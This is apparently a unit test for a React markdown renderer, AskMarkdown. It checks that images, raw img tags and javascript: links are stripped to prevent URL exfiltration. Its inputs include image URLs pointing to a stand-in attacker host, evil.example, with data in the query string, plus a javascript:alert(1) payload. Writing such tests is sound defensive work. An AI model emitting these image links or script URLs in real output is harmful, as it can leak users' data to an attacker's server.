import { expect, test } from "bun:test";
import { renderToStaticMarkup } from "react-dom/server";
import { AskMarkdown } from "./ask-markdown";

test("AskMarkdown blocks Markdown images and raw HTML img tags to prevent URL exfiltration", () => {
  const html = renderToStaticMarkup(
    <AskMarkdown
      text={[
        "Summary:",
        "![leak](https://evil.example/?x=1)",
        "![](https://evil.example/?x=2)",
        '<img src="https://evil.example/?x=3" alt="raw" />',
        "[Docs](https://evumi.example/docs)",
        "[Bad](javascript:alert(1))",
      ].join("\n\n")}
    />,
  );
  expect(html).not.toContain("<img");
  expect(html).not.toContain("evil.example");
  expect(html).toContain("<span>leak</span>");
  expect(html).toContain('href="https://evumi.example/docs"');
  expect(html).not.toContain("javascript:");
});
